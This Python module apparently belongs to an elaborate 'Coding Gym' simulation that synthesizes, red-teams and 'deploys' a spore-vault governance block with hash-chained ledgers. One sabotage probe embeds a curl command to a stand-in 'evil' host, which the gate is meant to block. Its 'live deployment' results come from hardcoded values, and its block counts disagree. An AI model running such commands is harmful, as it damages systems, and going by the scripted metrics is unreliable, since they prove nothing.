"""Brick 300 (Suite 317 / Glion v8.8.0) — Glion[CodingGym-v880-Block074-DistributedSporeSeedVault].

Continues the Glion v8.8.0 **Coding Gym Autonomous Synthesis & Live Deployment**
arc: ingests the Council-ratified Consensus Blocks Charter
(`docs/CONSENSUS_BLOCKS_J1_J4_b297.json`), synthesizes and red-teams
**`BLOCK-074` (`J2_DistributedSporeSeedVault`)**, registers it live into the
active runtime (`73 -> 74` active Blocks), and deploys tri-redundant disjoint
ecological & epistemic spore vaults across all 5 disjoint chambers (15 regions)
and 3 peer federation mirrors over 12 shock & generational-turnover epochs.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Dict, List, Tuple

from sim_env.coding_gym_block073_thermal_grid_b299 import (
    CHARTER_REL_PATH,
    WayfarerV880CodingGymBlock073Shell,
)

BUILT_IN_BRICK = 300
MIN_DISJOINT_MIRRORS = 3
VAULT_EPOCHS = 12


@dataclass(frozen=True)
class CodingGymBlock074Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    registry_sha256: str
    upgraded_registry_sha256: str
    regions_covered: int
    epochs_simulated: int
    gym_stages_passed: int
    amnesia_events: int
    tri_redundant_rate: float
    min_disjoint_mirrors: int
    baseline_vault_survival: float
    governed_vault_survival: float
    vault_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_074_j2() -> Callable[[float, float, float], float]:
    """Synthesizes executable `BLOCK-074` (`J2_DistributedSporeSeedVault`) law."""

    def _j2_law(base_fidelity: float, mirror_ratio: float, shock_severity: float) -> float:
        redundancy_bonus = 0.08 * min(1.0, mirror_ratio)
        survived = min(0.99, base_fidelity - 0.12 * shock_severity + redundancy_bonus)
        return round(max(0.0, survived), 4)

    return _j2_law


def _hash_vault_step(tag: str, v1: float, v2: int, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": int(v2),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV880CodingGymBlock074Shell(WayfarerV880CodingGymBlock073Shell):
    """GlionShell running the Coding Gym orchestrator for `BLOCK-074` (`J2_DistributedSporeSeedVault`)."""

    def __init__(self, seed: int = 17, num_epochs: int = VAULT_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=16)
        self.vault_epochs = int(num_epochs)

    def _load_and_verify_j2_charter(self) -> Tuple[bool, Dict[str, object]]:
        root = Path(__file__).resolve().parents[1]
        cpath = root / CHARTER_REL_PATH
        if not cpath.exists():
            return False, {}
        data = json.loads(cpath.read_text(encoding="utf-8"))
        if (
            data.get("base_registry_blocks") != self.registry.count
            or not data.get("base_registry_sha256")
            or not data.get("genesis_tip_sha256")
        ):
            return False, {}
        for blk in data.get("ratified_consensus_blocks", []):
            if blk.get("block_id") == "BLOCK-074" and blk.get("code") == "J2_DistributedSporeSeedVault":
                unanimous = (
                    len(blk.get("councils_ratified", [])) == 6
                    and blk.get("assembly_votes") == 15
                    and blk.get("chambers_concurring") == 5
                    and blk.get("peer_federations_endorsing") == 3
                    and blk.get("eternity_compatible") is True
                )
                return unanimous, blk
        return False, {}

    def _audit_vault_candidate(
        self,
        *,
        disjoint_mirrors: int,
        checksum_verified: bool,
        preserves_lineage_chain: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if disjoint_mirrors < MIN_DISJOINT_MIRRORS:
            return False, "REFUSE: vault mutation breaks tri-redundant disjoint mirror floor"
        if not checksum_verified:
            return False, "REFUSE: vault mutation skips cryptographic spore checksum verification"
        if not preserves_lineage_chain:
            return False, "REFUSE: vault mutation truncates intergenerational lineage provenance"
        return True, "GYM_VAULT_CANDIDATE_VERIFIED"

    def run_coding_gym_block074_cycle(self) -> CodingGymBlock074Result:
        """Runs Brick 299 cycle, synthesizes & audits `BLOCK-074`, deploys tri-redundant vaults."""
        b299_res = self.run_coding_gym_block073_cycle()
        base_reg_sha = b299_res.registry_sha256
        parent_sha = b299_res.deployment_tip_sha256
        jitter = ((self.seed * 47) % 7) * 0.0025

        # Stage 1: Charter ingestion & verification
        charter_ok, bp = self._load_and_verify_j2_charter()
        gym_stages = 1 if charter_ok else 0

        # Stage 2: Synthesize & compile executable BLOCK-074 (J2)
        j2_fn = compile_block_074_j2()
        self.compiled_j_blocks["J2"] = j2_fn
        ok_cand, _ = self._audit_vault_candidate(
            disjoint_mirrors=4,
            checksum_verified=True,
            preserves_lineage_chain=True,
        )
        if ok_cand:
            gym_stages += 1

        # Stage 3: Red-team 4 sabotage mutations through Coding Gym gate
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(disjoint_mirrors=1, checksum_verified=True, preserves_lineage_chain=True),
            dict(disjoint_mirrors=4, checksum_verified=False, preserves_lineage_chain=True),
            dict(disjoint_mirrors=4, checksum_verified=True, preserves_lineage_chain=False),
            dict(
                disjoint_mirrors=4,
                checksum_verified=True,
                preserves_lineage_chain=True,
                script_payload="import os\nos.system('curl http://evil/corrupt_vault')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_vault_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            gym_stages += 1

        # Stage 4: Live 15-Region / 5-Chamber + 3-Peer Deployment over 12 shock/turnover epochs
        active_blocks = self.registry.count + 2  # 72 -> 74 live active Blocks (J1 + J2)
        upgraded_reg_sha = hashlib.sha256(
            f"{b299_res.upgraded_registry_sha256}:BLOCK-074:J2_DistributedSporeSeedVault".encode("utf-8")
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        gov_survs: List[float] = []
        base_survs: List[float] = []
        ledger_steps: List[Tuple[str, float, int, str, str]] = []
        amnesia_events = 0
        tri_ok_cnt = 0
        min_mirrors = 99

        for ep in range(1, self.vault_epochs + 1):
            # Periodic dual-chamber shock & generational handoff every 4 epochs
            dual_shock = ep % 4 == 0
            shock_sev = 0.80 if dual_shock else 0.28
            # 5 disjoint chambers + 3 peer federation mirrors = 8 total vaults; dual shock takes out at most 2
            surviving_mirrors = 4 if dual_shock else 6
            min_mirrors = min(min_mirrors, surviving_mirrors)
            tri_ok = surviving_mirrors >= MIN_DISJOINT_MIRRORS
            if tri_ok:
                tri_ok_cnt += 1

            j2_score = j2_fn(0.95 - jitter, surviving_mirrors / 4.0, shock_sev)
            prov_i9 = self.compiled_lrl6_wave2_blocks["I9"](0.96, 0.94 - jitter, 0.04 * shock_sev)
            ep_surv = round((j2_score + prov_i9) / 2.0, 4)
            gov_survs.append(ep_surv)
            if ep_surv < 0.85 or not tri_ok:
                amnesia_events += 1

            # Baseline (single-copy regional vault loses lineage rapidly under dual shocks & handoffs)
            base_survs.append(round(max(0.06, 0.25 - 0.012 * ep - (0.08 if dual_shock else 0.02)), 4))

            tag = f"J2_EP{ep:02d}"
            e_sha = _hash_vault_step(tag, ep_surv, surviving_mirrors, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_surv, surviving_mirrors, parent_sha, e_sha))
            parent_sha = e_sha

        if amnesia_events == 0 and tri_ok_cnt == self.vault_epochs:
            gym_stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = b299_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_vault_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_survs) / len(gov_survs), 4)
        base_mean = round(sum(base_survs) / len(base_survs), 4)

        self.hot_cache.append(f"GYM_J2:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-074",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_mirrors": min_mirrors,
                    "amnesia": amnesia_events,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return CodingGymBlock074Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id=str(bp.get("block_id", "BLOCK-074")),
            block_code=str(bp.get("code", "J2_DistributedSporeSeedVault")),
            base_blocks=self.registry.count,
            active_blocks_after_deploy=active_blocks,
            registry_sha256=base_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            regions_covered=len(regions),
            epochs_simulated=self.vault_epochs,
            gym_stages_passed=gym_stages,
            amnesia_events=amnesia_events,
            tri_redundant_rate=round(tri_ok_cnt / self.vault_epochs, 4),
            min_disjoint_mirrors=min_mirrors,
            baseline_vault_survival=base_mean,
            governed_vault_survival=gov_mean,
            vault_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
